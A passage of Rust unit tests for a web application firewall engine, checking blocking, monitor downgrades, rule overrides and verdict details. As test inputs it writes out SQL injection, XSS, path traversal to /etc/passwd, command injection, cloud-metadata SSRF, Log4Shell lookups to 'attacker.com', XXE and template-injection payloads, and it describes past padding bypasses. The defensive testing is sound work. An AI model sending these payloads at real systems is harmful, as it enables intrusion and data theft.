    fn passes_clean_request() {
        let e = engine();
        let v = e.inspect(&req("GET", "/api/users", "page=1&limit=20"));
        assert_eq!(v.action, WafAction::Pass, "details: {}", v.details);
        assert_eq!(v.score, 0);
        assert!(v.matched_rules.is_empty());
    }

    #[test]
    fn managed_rules_set_to_off_are_not_evaluated() {
        let mut scanner = req("GET", "/", "");
        scanner
            .headers
            .retain(|(k, _)| !k.eq_ignore_ascii_case("User-Agent"));
        scanner
            .headers
            .push(("User-Agent".into(), "sqlmap/1.7".into()));
        // Without the override the scanner UA blocks through PINGWAF-1010.
        assert_eq!(engine().inspect(&scanner).action, WafAction::Block);

        // With the off override the rule is gone entirely: no verdict, no
        // event, no matched rule.
        let cfg = WafEngineConfig {
            disabled_managed_rules: ["PINGWAF-1010".to_string()]
                .into_iter()
                .collect(),
            ..Default::default()
        };
        let v = WafEngine::new(&cfg).inspect(&scanner);
        assert_eq!(v.action, WafAction::Pass, "details: {}", v.details);
        assert!(v.matched_rules.is_empty());
        assert_eq!(v.breakdown.total, 0);

        // Other managed rules keep enforcing on the same engine.
        let r = req("GET", "/api/users", "id=1' OR 1=1 --");
        let v = WafEngine::new(&cfg).inspect(&r);
        assert_eq!(v.action, WafAction::Block);
        assert!(!v.matched_rules.is_empty());
    }

    #[test]
    fn php_upload_progress_managed_rule_blocks_at_strict_only() {
        let body = concat!(
            "------B\r\n",
            "Content-Disposition: form-data; name=\"PHP_SESSION_UPLOAD_PROGRESS\"",
            "\r\n\r\nx\r\n------B\r\n",
            "Content-Disposition: form-data; name=\"f\"; filename=\"a.txt\"",
            "\r\n\r\nAAAA\r\n------B--\r\n",
        );
        let mut r = req("POST", "/index.php", "");
        // Wire header names reach the engine already lower-cased (the http
        // layer normalises them) and the expression looks them up verbatim.
        r.headers = vec![
            (
                "content-type".into(),
                "multipart/form-data; boundary=----B".into(),
            ),
            (
                "cookie".into(),
                "PHPSESSID=abcdefghijklmnopqrstuvwxyz".into(),
            ),
            // Kept so PINGWAF-1011 (empty UA) does not add a Challenge to the
            // monitored verdict under test.
            ("user-agent".into(), "Mozilla/5.0".into()),
        ];
        r.body = Some(bytes::Bytes::from(body.as_bytes().to_vec()));

        // Advanced-mode sites run Strict: the only level that ships the rule,
        // and the only one where `http.request.body` is ever populated.
        let strict = WafEngine::new(&WafEngineConfig {
            level: WafLevel::Strict,
            ..Default::default()
        });
        let v = strict.inspect(&r);
        assert_eq!(v.action, WafAction::Block, "details: {}", v.details);
        assert!(v.matched_rules.iter().any(|id| id == "PINGWAF-1070"));

        // A mixed-case media type is legal on the wire (RFC 2045) and must
        // still block.
        let mut upper = r.clone();
        upper.headers[0].1 = "MULTIPART/FORM-DATA; boundary=----B".to_string();
        let v = strict.inspect(&upper);
        assert_eq!(v.action, WafAction::Block, "details: {}", v.details);

        // Normal level does not ship it at all.
        let normal = WafEngine::new(&WafEngineConfig {
            level: WafLevel::Normal,
            ..Default::default()
        });
        let v = normal.inspect(&r);
        assert!(!v.matched_rules.iter().any(|id| id == "PINGWAF-1070"));

        // The per-rule monitor switch keeps detection but drops enforcement.
        let monitored = WafEngine::new(&WafEngineConfig {
            level: WafLevel::Strict,
            monitor_managed_rules: ["PINGWAF-1070".to_string()]
                .into_iter()
                .collect(),
            ..Default::default()
        });
        let v = monitored.inspect(&r);
        assert_eq!(v.action, WafAction::Monitor, "details: {}", v.details);
        assert!(v.matched_rules.iter().any(|id| id == "PINGWAF-1070"));
    }

    #[test]
    fn managed_off_override_cannot_be_reintroduced_by_update_rules() {
        let mut e = WafEngine::new(&WafEngineConfig {
            disabled_managed_rules: ["PINGWAF-1010".to_string()]
                .into_iter()
                .collect(),
            ..Default::default()
        });
        // A hot rule update must not resurrect the disabled managed rule:
        // the drained managed set no longer contains it and user rules never
        // carry a `PINGWAF-` id.
        e.update_rules(Vec::new());
        let mut scanner = req("GET", "/", "");
        scanner
            .headers
            .retain(|(k, _)| !k.eq_ignore_ascii_case("User-Agent"));
        scanner
            .headers
            .push(("User-Agent".into(), "sqlmap/1.7".into()));
        let v = e.inspect(&scanner);
        assert_eq!(v.action, WafAction::Pass, "details: {}", v.details);
    }

    #[test]
    fn monitored_managed_rule_downgrades_block_to_monitor() {
        let mut r = req("GET", "/", "");
        r.headers
            .retain(|(k, _)| !k.eq_ignore_ascii_case("User-Agent"));
        r.headers.push(("User-Agent".into(), "sqlmap/1.7".into()));
        assert_eq!(engine().inspect(&r).action, WafAction::Block);

        let cfg = WafEngineConfig {
            monitor_managed_rules: ["PINGWAF-1010".to_string()]
                .into_iter()
                .collect(),
            ..Default::default()
        };
        let v = WafEngine::new(&cfg).inspect(&r);
        // Still detected — rule surfaces in matched_rules, the score stays in
        // the aggregate — but nothing lands in the blocking subset.
        assert_eq!(v.action, WafAction::Monitor);
        assert!(v.matched_rules.contains(&"PINGWAF-1010".to_string()));
        assert_eq!(v.breakdown.block_total, 0);
        assert!(v.breakdown.total > 0);
        assert!(v.details.contains("[monitored]"));
    }

    #[test]
    fn monitored_score_gate_downgrades_gate_verdict() {
        // With the critical fast path off, this request blocks only through
        // the SQLi family gate (PINGWAF-1002 fires on a sub-score of 60).
        let r = req("GET", "/api/users", "id=1' OR 1=1 --");
        let base = WafEngineConfig {
            fast_path_block_on_critical: false,
            ..Default::default()
        };
        assert_eq!(WafEngine::new(&base).inspect(&r).action, WafAction::Block);

        let cfg = WafEngineConfig {
            fast_path_block_on_critical: false,
            monitor_managed_rules: ["PINGWAF-1002".to_string()]
                .into_iter()
                .collect(),
            ..Default::default()
        };
        let v = WafEngine::new(&cfg).inspect(&r);
        assert_eq!(v.action, WafAction::Monitor);
        assert!(v.matched_rules.contains(&"PINGWAF-1002".to_string()));
        assert!(v.breakdown.total > 0);
        assert!(v.details.contains("[monitored]"));

        // The production configuration enables the critical fast path; the
        // per-rule monitor switch must still win over it.
        let cfg = WafEngineConfig {
            monitor_managed_rules: ["PINGWAF-1002".to_string()]
                .into_iter()
                .collect(),
            ..Default::default()
        };
        let v = WafEngine::new(&cfg).inspect(&r);
        assert_eq!(v.action, WafAction::Monitor);
        assert!(v.matched_rules.contains(&"PINGWAF-1002".to_string()));
        assert!(v.details.contains("[monitored]"));
    }

    /// A per-rule monitor switch may only suppress the fast path for the
    /// category that rule belongs to (2026-11-13 audit, P1). The previous
    /// implementation disabled the critical fast path for every family as
    /// soon as any managed rule was monitored, so monitoring one noisy SQLi
    /// rule silently downgraded command injection / traversal / SSRF /
    /// deserialization to monitor-only.
    #[test]
    fn monitoring_one_family_keeps_the_critical_fast_path_for_others() {
        let cfg = WafEngineConfig {
            monitor_managed_rules: ["PINGWAF-1002".to_string()]
                .into_iter()
                .collect(),
            ..Default::default()
        };
        let v = WafEngine::new(&cfg).inspect(&req(
            "GET",
            "/api/users",
            "q=$(whoami)",
        ));
        assert_eq!(v.action, WafAction::Block, "details: {}", v.details);

        // The monitored category itself still loses the fast path and is
        // decided by Stage 2 (PINGWAF-1002 is on monitor in this config).
        let v = WafEngine::new(&cfg).inspect(&req(
            "GET",
            "/api/users",
            "id=1' OR 1=1 --",
        ));
        assert_eq!(v.action, WafAction::Monitor, "details: {}", v.details);
    }

    /// Regression (2026-11-13 audit, P1): padding a form field past the old
    /// 256-byte "bulk content" threshold used to demote the hit to a 2-point
    /// weak signal. Filler is free, so that was a zero-cost bypass; typed body
    /// fields are now never demoted by length.
    #[test]
    fn padded_body_field_probe_blocks() {
        for e in [engine(), strict_engine()] {
            let mut r = req("POST", "/login", "");
            r.headers.push((
                "Content-Type".into(),
                "application/x-www-form-urlencoded".into(),
            ));
            r.body = Some(bytes::Bytes::from(format!(
                "password={}' OR 1=1 --",
                "A".repeat(300)
            )));
            let v = e.inspect(&r);
            assert_eq!(v.action, WafAction::Block, "details: {}", v.details);
        }
    }

    /// The soft deadline is a safety valve, not the primary bound: when it
    /// trips, deep detection stops and the verdict says so instead of reading
    /// as a clean pass.
    #[test]
    fn inspection_deadline_is_reported() {
        let cfg = WafEngineConfig {
            inspection_deadline: Duration::from_nanos(1),
            ..Default::default()
        };
        let v =
            WafEngine::new(&cfg).inspect(&req("GET", "/", "id=1' OR 1=1--"));
        assert!(v.details.contains("request=deadline"), "{}", v.details);
    }

    /// Regression (2026-11-13 audit, P1): a request whose scan surface was
    /// truncated must carry that fact in the verdict. The old behaviour
    /// dropped the bytes and returned a clean pass, so "pad the payload past
    /// an internal cap" was a stable bypass.
    #[test]
    fn truncated_scan_surface_is_visible_in_the_verdict() {
        let e = engine();

        let query = (0..300)
            .map(|i| format!("k{i}=v"))
            .collect::<Vec<_>>()
            .join("&");
        let v = e.inspect(&req("GET", "/", &query));
        assert!(
            v.details.contains("request=truncated(query-params)"),
            "{}",
            v.details
        );

        let body = (0..600)
            .map(|i| format!("k{i}=v"))
            .collect::<Vec<_>>()
            .join("&");
        let mut form = req("POST", "/login", "");
        form.headers.push((
            "content-type".into(),
            "application/x-www-form-urlencoded".into(),
        ));
        form.body = Some(bytes::Bytes::from(body));
        let v = e.inspect(&form);
        assert!(
            v.details.contains("request=truncated(form-params)"),
            "{}",
            v.details
        );

        // A body past the parse/scan cap is reported, not silently cut.
        let mut big = req("POST", "/upload", "");
        big.headers.push((
            "content-type".into(),
            "application/x-www-form-urlencoded".into(),
        ));
        big.body =
            Some(bytes::Bytes::from(format!("q={}", "A".repeat(300 * 1024))));
        let v = e.inspect(&big);
        assert!(
            v.details.contains("request=truncated(")
                && v.details.contains("body-scan-cap"),
            "{}",
            v.details
        );
    }

    /// D17: the verdict names the request surface a hit came from instead of
    /// merging query / header / body hits into one undifferentiated blob.
    #[test]
    fn verdict_details_name_the_hit_surface() {
        let e = engine();

        let query = e.inspect(&req("GET", "/api/users", "id=1' OR 1=1 --"));
        assert!(query.details.contains("surface=query"), "{}", query.details);

        let mut body_req = req("POST", "/api/users", "");
        body_req.body =
            Some(bytes::Bytes::from(b"q=<script>alert(1)</script>".to_vec()));
        let body = e.inspect(&body_req);
        assert!(body.details.contains("surface=body"), "{}", body.details);

        let mut header_req = req("GET", "/", "");
        header_req
            .headers
            .push(("X-Forwarded-Host".into(), "1' OR 1=1 --".into()));
        let header = e.inspect(&header_req);
        assert!(
            header.details.contains("surface=header"),
            "{}",
            header.details
        );

        let path = e.inspect(&req("GET", "/files/../../etc/passwd", ""));
        assert!(path.details.contains("surface=path"), "{}", path.details);
    }

    /// D17: a request hit on several surfaces aggregates them, so an operator
    /// sees `surfaces=query,body` rather than only the first hit.
    #[test]
    fn several_hit_surfaces_are_aggregated() {
        let e = engine();
        let mut r = req("POST", "/api/users", "id=1' OR 1=1 --");
        r.body =
            Some(bytes::Bytes::from(b"q=<script>alert(1)</script>".to_vec()));
        let v = e.inspect(&r);
        assert!(v.details.contains("surface=query"), "{}", v.details);
        assert!(v.details.contains("surfaces=query,body"), "{}", v.details);
    }

    /// D17: the marker only ever carries fixed vocabulary words — never rule
    /// internals or request content.
    #[test]
    fn surface_marker_leaks_no_rule_detail() {
        let e = engine();
        let v = e.inspect(&req("GET", "/api/users", "id=1' OR 1=1 --"));
        for part in v.details.split("; ") {
            if let Some(names) = part.strip_prefix("surfaces=") {
                for name in names.split(',') {
                    assert!(
                        matches!(name, "query" | "header" | "body" | "path"),
                        "unexpected surface name {name}"
                    );
                }
            }
        }
    }

    #[test]
    fn blocks_sqli_in_query() {
        let e = engine();
        let v = e.inspect(&req("GET", "/api/users", "id=1' OR 1=1 --"));
        assert!(matches!(v.action, WafAction::Block | WafAction::Monitor));
        assert!(v.score > 0);
        assert!(!v.matched_rules.is_empty());
    }

    #[test]
    fn blocks_union_select() {
        let e = engine();
        let v = e.inspect(&req(
            "GET",
            "/api/users",
            "id=1 UNION SELECT username, password FROM users",
        ));
        assert!(matches!(v.action, WafAction::Block | WafAction::Monitor));
    }

    #[test]
    fn blocks_xss_script() {
        let e = engine();
        let v =
            e.inspect(&req("GET", "/search", "q=<script>alert(1)</script>"));
        assert!(matches!(v.action, WafAction::Block | WafAction::Monitor));
    }

    #[test]
    fn blocks_xss_onerror() {
        let e = engine();
        let v =
            e.inspect(&req("GET", "/search", "q=<img src=x onerror=alert(1)>"));
        assert!(matches!(v.action, WafAction::Block | WafAction::Monitor));
    }

    #[test]
    fn blocks_path_traversal() {
        let e = engine();
        let v = e.inspect(&req("GET", "/files", "p=../../etc/passwd"));
        assert!(matches!(v.action, WafAction::Block | WafAction::Monitor));
    }

    #[test]
    fn blocks_double_encoded_traversal() {
        let e = engine();
        let v = e.inspect(&req(
            "GET",
            "/files",
            "p=%252e%252e%252f%252e%252e%252fetc%252fpasswd",
        ));
        assert!(matches!(v.action, WafAction::Block | WafAction::Monitor));
    }

    #[test]
    fn blocks_command_injection() {
        let e = engine();
        let v = e.inspect(&req("GET", "/api", "cmd=;cat /etc/passwd"));
        assert!(matches!(v.action, WafAction::Block | WafAction::Monitor));
    }

    #[test]
    fn blocks_command_substitution() {
        let e = engine();
        let v = e.inspect(&req("GET", "/api", "cmd=$(whoami)"));
        assert!(matches!(v.action, WafAction::Block | WafAction::Monitor));
    }

    #[test]
    fn blocks_ssrf_metadata() {
        let e = engine();
        let v = e.inspect(&req(
            "GET",
            "/proxy",
            "url=http://169.254.169.254/latest/",
        ));
        assert!(matches!(v.action, WafAction::Block | WafAction::Monitor));
    }

    #[test]
    fn monitor_mode_does_not_block() {
        let cfg = WafEngineConfig {
            mode: WafMode::Monitor,
            ..Default::default()
        };
        let e = WafEngine::new(&cfg);
        let v = e.inspect(&req("GET", "/api/users", "id=1' OR 1=1 --"));
        assert_eq!(v.action, WafAction::Monitor);
        assert!(v.score > 0);
        // The score path asked to block; the site mode downgraded it. The
        // suppression is recorded instead of being silently swallowed, as one
        // trailing, machine-readable phrase (docs/api.md quotes it verbatim).
        assert!(
            v.details.ends_with(
                "downgraded=true would_enforce=block cause=site-mode-monitor"
            ),
            "{}",
            v.details
        );
    }

    #[test]
    fn monitor_mode_keeps_the_rule_action_visible() {
        let custom = CompiledRule::compile(
            "BLOCK-SECRET",
            "block /secret",
            r#"http.request.uri.path starts_with "/secret""#,
            RuleAction::Block,
            5,
            vec!["custom".into()],
        )
        .unwrap();
        let r = req("GET", "/secret/data", "");

        // Monitor semantics are unchanged — the request goes through …
        let monitor = WafEngineConfig {
            mode: WafMode::Monitor,
            rules: vec![custom.clone()],
            ..Default::default()
        };
        let v = WafEngine::new(&monitor).inspect(&r);
        assert_eq!(v.action, WafAction::Monitor);
        // … while the event says a block rule was suppressed by the site mode,
        // and keeps the action the rule was configured with.
        assert!(v.details.contains("rule_action=block"), "{}", v.details);
        assert!(v.details.contains("downgraded=true"), "{}", v.details);
        assert!(v.details.contains("would_enforce=block"), "{}", v.details);
        assert!(
            v.details.contains("cause=site-mode-monitor"),
            "{}",
            v.details
        );

        // Block mode enforces and has nothing to downgrade.
        let blocking = WafEngineConfig {
            rules: vec![custom],
            ..Default::default()
        };
        let v = WafEngine::new(&blocking).inspect(&r);
        assert_eq!(v.action, WafAction::Block);
        assert!(v.details.contains("rule_action=block"), "{}", v.details);
        assert!(!v.details.contains("downgraded=true"), "{}", v.details);
    }

    #[test]
    fn monitor_mode_marks_a_downgraded_challenge() {
        let custom = CompiledRule::compile(
            "CHALLENGE-SECRET",
            "challenge /secret",
            r#"http.request.uri.path starts_with "/secret""#,
            RuleAction::Challenge,
            4,
            vec![],
        )
        .unwrap();
        let cfg = WafEngineConfig {
            mode: WafMode::Monitor,
            rules: vec![custom],
            ..Default::default()
        };
        let v = WafEngine::new(&cfg).inspect(&req("GET", "/secret/data", ""));
        assert_eq!(v.action, WafAction::Monitor);
        assert!(v.details.contains("rule_action=challenge"), "{}", v.details);
        assert!(
            v.details.contains("would_enforce=challenge"),
            "{}",
            v.details
        );
    }

    #[test]
    fn off_mode_skips_everything() {
        let cfg = WafEngineConfig {
            mode: WafMode::Off,
            ..Default::default()
        };
        let e = WafEngine::new(&cfg);
        let v = e.inspect(&req("GET", "/api/users", "id=1' OR 1=1 --"));
        assert_eq!(v.action, WafAction::Pass);
        assert_eq!(v.score, 0);
    }

    #[test]
    fn allow_rule_short_circuits() {
        let custom = CompiledRule::compile(
            "ALLOW-HEALTH",
            "allow health checks",
            r#"http.request.uri.path eq "/healthz""#,
            RuleAction::Allow,
            1,
            vec!["allow".into()],
        )
        .unwrap();
        let cfg = WafEngineConfig {
            rules: vec![custom],
            ..Default::default()
        };
        let e = WafEngine::new(&cfg);
        let v = e.inspect(&req("GET", "/healthz", "id=1' OR 1=1 --"));
        assert_eq!(v.action, WafAction::Pass);
    }

    #[test]
    fn block_rule_on_path() {
        let custom = CompiledRule::compile(
            "BLOCK-SECRET",
            "block /secret",
            r#"http.request.uri.path starts_with "/secret""#,
            RuleAction::Block,
            5,
            vec!["custom".into()],
        )
        .unwrap();
        let cfg = WafEngineConfig {
            rules: vec![custom],
            ..Default::default()
        };
        let e = WafEngine::new(&cfg);
        let v = e.inspect(&req("GET", "/secret/data", ""));
        assert!(matches!(v.action, WafAction::Block | WafAction::Monitor));
        assert!(v.matched_rules.contains(&"BLOCK-SECRET".to_string()));
    }

    #[test]
    fn compile_keeps_a_shared_rule_id() {
        // The control plane's per-site rule bundle owns one `Arc<str>` per
        // id/name; compilation must keep the pointer instead of copying the
        // string, so a site's engine and its cache entry share the bytes.
        let id: std::sync::Arc<str> = std::sync::Arc::from("SHARED-1");
        let rule = CompiledRule::compile(
            std::sync::Arc::clone(&id),
            "shared name",
            r#"http.request.uri.path eq "/x""#,
            RuleAction::Block,
            3,
            Vec::new(),
        )
        .unwrap();
        assert!(std::sync::Arc::ptr_eq(&rule.id, &id));
    }

    #[test]
    fn rule_name_lookup_covers_custom_rules_only() {
        let custom = CompiledRule::compile(
            "CUSTOM-NAME",
            "custom display name",
            r#"http.request.uri.path starts_with "/x""#,
            RuleAction::Block,
            3,
            Vec::new(),
        )
        .unwrap();
        let e = WafEngine::new(&WafEngineConfig {
            rules: vec![custom],
            ..Default::default()
        });
        assert_eq!(e.rule_name("CUSTOM-NAME"), Some("custom display name"));
        // Managed rules are excluded: the plugin's old per-site name map only
        // covered custom rules, so a managed-rule event carries no name.
        assert_eq!(e.rule_name("PINGWAF-1001"), None);
        assert_eq!(e.rule_name("missing"), None);
    }

    /// L3-006: when a custom rule enforces the block, `enforced_rule_id`
    /// names that rule even though `matched_rules` leads with detection
    /// signatures; a monitor downgrade clears it.
    #[test]
    fn enforced_rule_id_names_the_enforcing_rule() {
        let detector = CompiledRule::compile(
            "PINGWAF-1051",
            "long uri",
            r#"http.request.uri.path starts_with "/long""#,
            RuleAction::Log,
            3,
            vec!["managed".into()],
        )
        .unwrap();
        let blocker = CompiledRule::compile(
            "59cee22a-enforce",
            "block long uri",
            r#"http.request.uri.path starts_with "/long""#,
            RuleAction::Block,
            3,
            vec!["custom".into()],
        )
        .unwrap();
        let cfg = WafEngineConfig {
            rules: vec![detector, blocker],
            ..Default::default()
        };
        let e = WafEngine::new(&cfg);
        let v = e.inspect(&req("GET", "/long/uri", ""));
        assert_eq!(v.action, WafAction::Block);
        assert!(v.matched_rules.contains(&"PINGWAF-1051".to_string()));
        assert_eq!(
            v.enforced_rule_id.as_deref(),
            Some("59cee22a-enforce"),
            "details: {}",
            v.details
        );
    }

    #[test]
    fn rule_exception_only_skips_the_target_for_matching_requests() {
        use crate::rules::expression::parse_expression;
        let rule = |id, expression| {
            CompiledRule::compile(
                id,
                id,
                expression,
                RuleAction::Block,
                3,
                Vec::new(),
            )
            .unwrap()
        };
        let engine = WafEngine::new(&WafEngineConfig {
            rules: vec![
                rule("target", r#"http.request.uri.path starts_with "/sample""#),
                rule("other", r#"http.request.uri.query eq "mode=other""#),
            ],
            rule_exceptions: HashMap::from([(
                "target".to_string(),
                vec![parse_expression(
                    r#"http.request.uri.path eq "/sample" and http.request.method eq "GET""#,
                ).unwrap()],
            )]),
            enable_managed_rules: false,
            ..Default::default()
        });

        assert_eq!(
            engine.inspect(&req("GET", "/sample", "")).action,
            WafAction::Pass
        );
        assert_eq!(
            engine
                .inspect(&req("POST", "/sample", ""))
                .enforced_rule_id
                .as_deref(),
            Some("target"),
        );
        assert_eq!(
            engine
                .inspect(&req("GET", "/sample", "mode=other"))
                .enforced_rule_id
                .as_deref(),
            Some("other"),
        );
    }

    #[test]
    fn rule_exception_can_target_a_managed_rule() {
        use crate::rules::expression::parse_expression;
        let engine = WafEngine::new(&WafEngineConfig {
            enable_managed_rules: true,
            rule_exceptions: HashMap::from([(
                "PINGWAF-1010".to_string(),
                vec![parse_expression(r#"http.request.uri.path eq "/sample""#)
                    .unwrap()],
            )]),
            ..Default::default()
        });
        let mut request = req("GET", "/sample", "");
        request.headers[0].1 = "sqlmap".into();
        assert_eq!(engine.inspect(&request).action, WafAction::Pass);
        request.path = "/other".into();
        assert_eq!(
            engine.inspect(&request).enforced_rule_id.as_deref(),
            Some("PINGWAF-1010"),
        );
    }

    #[test]
    fn custom_rule_monitor_mode_downgrades_block() {
        let custom = CompiledRule::compile(
            "BLOCK-SECRET",
            "block /secret",
            r#"http.request.uri.path starts_with "/secret""#,
            RuleAction::Block,
            5,
            vec!["custom".into()],
        )
        .unwrap();

        // Without the per-rule monitor switch the custom rule enforces.
        let cfg = WafEngineConfig {
            rules: vec![custom.clone()],
            ..Default::default()
        };
        let v = WafEngine::new(&cfg).inspect(&req("GET", "/secret/data", ""));
        assert_eq!(v.action, WafAction::Block);

        // With the monitor switch the hit is still detected and scored, but
        // the rule's own action never enforces.
        let cfg = WafEngineConfig {
            rules: vec![custom],
            monitor_custom_rules: ["BLOCK-SECRET".to_string()]
                .into_iter()
                .collect(),
            ..Default::default()
        };
        let v = WafEngine::new(&cfg).inspect(&req("GET", "/secret/data", ""));
        assert_eq!(v.action, WafAction::Monitor);
        assert!(v.matched_rules.contains(&"BLOCK-SECRET".to_string()));
        assert!(v.details.contains("[monitored]"));
        assert!(v.breakdown.total > 0);
    }

    #[test]
    fn cidr_rule_matches_internal_ip() {
        let custom = CompiledRule::compile(
            "ALLOW-INTERNAL",
            "allow internal",
            "ip.src in {10.0.0.0/8}",
            RuleAction::Allow,
            1,
            vec![],
        )
        .unwrap();
        let cfg = WafEngineConfig {
            rules: vec![custom],
            ..Default::default()
        };
        let e = WafEngine::new(&cfg);
        let mut r = req("GET", "/api", "id=1' OR 1=1 --");
        r.client_ip = "10.1.2.3".into();
        let v = e.inspect(&r);
        assert_eq!(v.action, WafAction::Pass);
    }

    #[test]
    fn body_payload_detected() {
        let e = engine();
        let mut r = req("POST", "/api/comment", "");
        r.headers.push((
            "Content-Type".into(),
            "application/x-www-form-urlencoded".into(),
        ));
        r.body = Some(bytes::Bytes::from(
            b"comment=<script>alert(1)</script>&author=bob".to_vec(),
        ));
        let v = e.inspect(&r);
        assert!(matches!(v.action, WafAction::Block | WafAction::Monitor));
    }

    #[test]
    fn hot_reload_rules() {
        let mut e = engine();
        let initial = e.rule_count();
        let custom = CompiledRule::compile(
            "CUSTOM-1",
            "custom",
            r#"http.host eq "blocked.com""#,
            RuleAction::Block,
            4,
            vec![],
        )
        .unwrap();
        e.update_rules(vec![custom]);
        // Managed rules preserved, plus one custom.
        assert_eq!(e.rule_count(), initial + 1);
    }

    #[test]
    fn http2_authority_only_host_reaches_waf_rules() {
        // HTTP/2 carries the host in the URI authority, not in the ordinary
        // header list. The site router resolves it; the WAF must use that
        // effective host instead of only scanning headers.
        let custom = CompiledRule::compile(
            "SSRF-EXEMPT",
            "exempt subscription endpoint",
            r#"http.host eq "api.example.com" and http.request.method eq "GET" and http.request.uri.path eq "/v1/subscribe""#,
            RuleAction::Block,
            1,
            vec![],
        )
        .unwrap();
        let e = WafEngine::new(&WafEngineConfig {
            rules: vec![custom],
            ..Default::default()
        });

        let mut r = req("GET", "/v1/subscribe", "");
        r.host = "api.example.com".into();
        r.headers.clear();
        r.protocol = "HTTP/2.0".into();
        let v = e.inspect(&r);
        assert!(
            matches!(v.action, WafAction::Block),
            "authority-only host did not match: {v:?}"
        );

        let mut wrong_path = r.clone();
        wrong_path.path = "/v1/other".into();
        assert_eq!(e.inspect(&wrong_path).action, WafAction::Pass);

        let mut wrong_method = r.clone();
        wrong_method.method = "POST".into();
        assert_eq!(e.inspect(&wrong_method).action, WafAction::Pass);
    }

    #[test]
    fn log4shell_in_user_agent_blocked() {
        let e = engine();
        let mut r = req("GET", "/", "");
        r.headers.push((
            "User-Agent".into(),
            "${jndi:ldap://attacker.com/x}".into(),
        ));
        let v = e.inspect(&r);
        assert!(matches!(v.action, WafAction::Block | WafAction::Monitor));
    }

    #[test]
    fn xxe_in_body_blocked() {
        let e = engine();
        let mut r = req("POST", "/api/xml", "");
        r.body = Some(bytes::Bytes::from(
            br#"<?xml version="1.0"?><!DOCTYPE foo [<!ENTITY xxe SYSTEM "file:///etc/passwd">]><foo>&xxe;</foo>"#
                .to_vec(),
        ));
        let v = e.inspect(&r);
        assert!(matches!(v.action, WafAction::Block | WafAction::Monitor));
    }

    #[test]
    fn verdict_breakdown_populated() {
        let e = engine();
        let v =
            e.inspect(&req("GET", "/api/users", "id=1' UNION SELECT 1,2,3 --"));
        assert!(v.breakdown.total > 0);
        assert!(v.breakdown.sqli_score > 0);
        assert!(!matches!(v.breakdown.overall_class, ScoreClass::Clean));
    }

    fn strict_engine() -> WafEngine {
        WafEngine::new(&WafEngineConfig {
            level: WafLevel::Strict,
            ..Default::default()
        })
    }

    #[test]
    fn category_and_stack_monitor_set_helpers() {
        // CategorySet: unknown names ignored, empty default = enforce all.
        let set = CategorySet::from_names(["sqli", "nonsense", "xss"]);
        assert!(set.contains_category(AttackCategory::SqlInjection));
        assert!(set.contains_category(AttackCategory::Xss));
        assert!(!set.contains_category(AttackCategory::CommandInjection));
        assert!(CategorySet::default().is_empty());

        // StackSet::from_names_exact does NOT force GENERIC (unlike
        // from_names), so an empty monitor set means "nothing downgraded".
        let java = StackSet::from_names_exact(["java"]);
        assert!(java.contains(StackSet::JAVA));
        assert!(!java.contains(StackSet::GENERIC));
        assert!(StackSet::from_names(["java"]).contains(StackSet::GENERIC));
        assert!(StackSet::GENERIC.except_generic().is_empty());
        assert!(java.except_generic().intersects(StackSet::JAVA));
        assert!(StackSet::EMPTY.is_empty());
    }

    #[test]
    fn monitored_category_downgrades_block_to_monitor() {
        // Path-segment tautology is a critical SQLi shape that blocks by
        // default via the Stage-1 fast path.
        let r = req("GET", "/a/1' or ''='/b", "");
        assert_eq!(engine().inspect(&r).action, WafAction::Block);

        // With sqli monitored the same request is still detected —
        // aggregate score, [monitored] details — but only Monitor.
        let cfg = WafEngineConfig {
            monitor_categories: CategorySet::from_names(["sqli"]),
            ..WafEngineConfig::default()
        };
        let v = WafEngine::new(&cfg).inspect(&r);
        assert_eq!(v.action, WafAction::Monitor);
        assert_eq!(v.breakdown.block_total, 0);
        assert!(v.breakdown.total > 0);
        assert!(v.details.contains("[monitored]"));
    }

    #[test]
    fn monitored_category_keeps_other_families_blocking() {
        // RCE shapes stay blocking while sqli is downgraded.
        let cfg = WafEngineConfig {
            monitor_categories: CategorySet::from_names(["sqli"]),
            ..WafEngineConfig::default()
        };
        let m = WafEngine::new(&cfg);
        let v = m.inspect(&req("GET", "/ax--exec=`id`--remote", ""));
        assert_eq!(v.action, WafAction::Block);
    }

    #[test]
    fn monitored_stack_downgrades_scoped_hits_only() {
        let cfg = WafEngineConfig {
            monitor_stacks: StackSet::from_names_exact(["java"]),
            ..WafEngineConfig::default()
        };
        let m = WafEngine::new(&cfg);
        // The Java-scoped Log4Shell needle is downgraded…
        let mut r = req("GET", "/", "");
        r.headers.push((
            "User-Agent".into(),
            "${jndi:ldap://attacker.com/x}".into(),
        ));
        let v = m.inspect(&r);
        assert!(matches!(v.action, WafAction::Monitor | WafAction::Pass));
        // …while the language-agnostic SQLi shape still blocks.
        let r = req("GET", "/a/1' or ''='/b", "");
        assert_eq!(m.inspect(&r).action, WafAction::Block);
    }

    #[test]
    fn monitored_ssti_downgrades_expr_hits_at_strict() {
        let cfg = WafEngineConfig {
            level: WafLevel::Strict,
            monitor_categories: CategorySet::from_names(["ssti"]),
            ..WafEngineConfig::default()
        };
        let m = WafEngine::new(&cfg);
        let v = m.inspect(&req(
            "GET",
            "/page",
            "tpl=${\"freemarker.template.utility.Execute\"?new()(\"id\")}",
        ));
        assert!(
            matches!(v.action, WafAction::Monitor | WafAction::Pass),
            "got {:?} details: {}",
            v.action,
            v.details
        );
        // The expr contribution reached the aggregate but not the blocking
        // subset, so the strict RCE gate (PINGWAF-1061) cannot fire on it.
        assert_eq!(v.breakdown.block_rce_score, 0);
    }

    #[test]
    fn blocks_log4shell_in_query() {
        // Regression guard: the benchmark showed this payload shape slipping
        // through, so pin the full-pipeline behavior.
        let e = engine();
        let v = e.inspect(&req(
            "GET",
            "/solr/admin/cores",
            "action=${jndi:ldap://${sys:java.version}.example.com}",
        ));
        assert_eq!(v.action, WafAction::Block, "details: {}", v.details);
    }

    #[test]
    fn referer_sqli_is_not_blocked_in_normal() {
        // A Referer quoting an SQL payload is search-result noise, not an
        // injection attempt — it must score, not block.
        let e = engine();
        let mut r = req("GET", "/article", "id=1");
        r.headers.push((
            "Referer".into(),
            "https://google.com/search?q=1' UNION SELECT password FROM users --"
                .into(),
        ));
        let v = e.inspect(&r);
        assert_ne!(v.action, WafAction::Block, "details: {}", v.details);
        assert!(matches!(v.action, WafAction::Pass | WafAction::Monitor));
    }

    #[test]
    fn strict_blocks_rce_command_substitution() {
        let e = strict_engine();
        let v = e.inspect(&req(
            "GET",
            "/login/index.php",
            "login=$(ping${IFS}-nc${IFS}2${IFS}`whoami`.)",
        ));
        assert_eq!(v.action, WafAction::Block, "details: {}", v.details);
    }

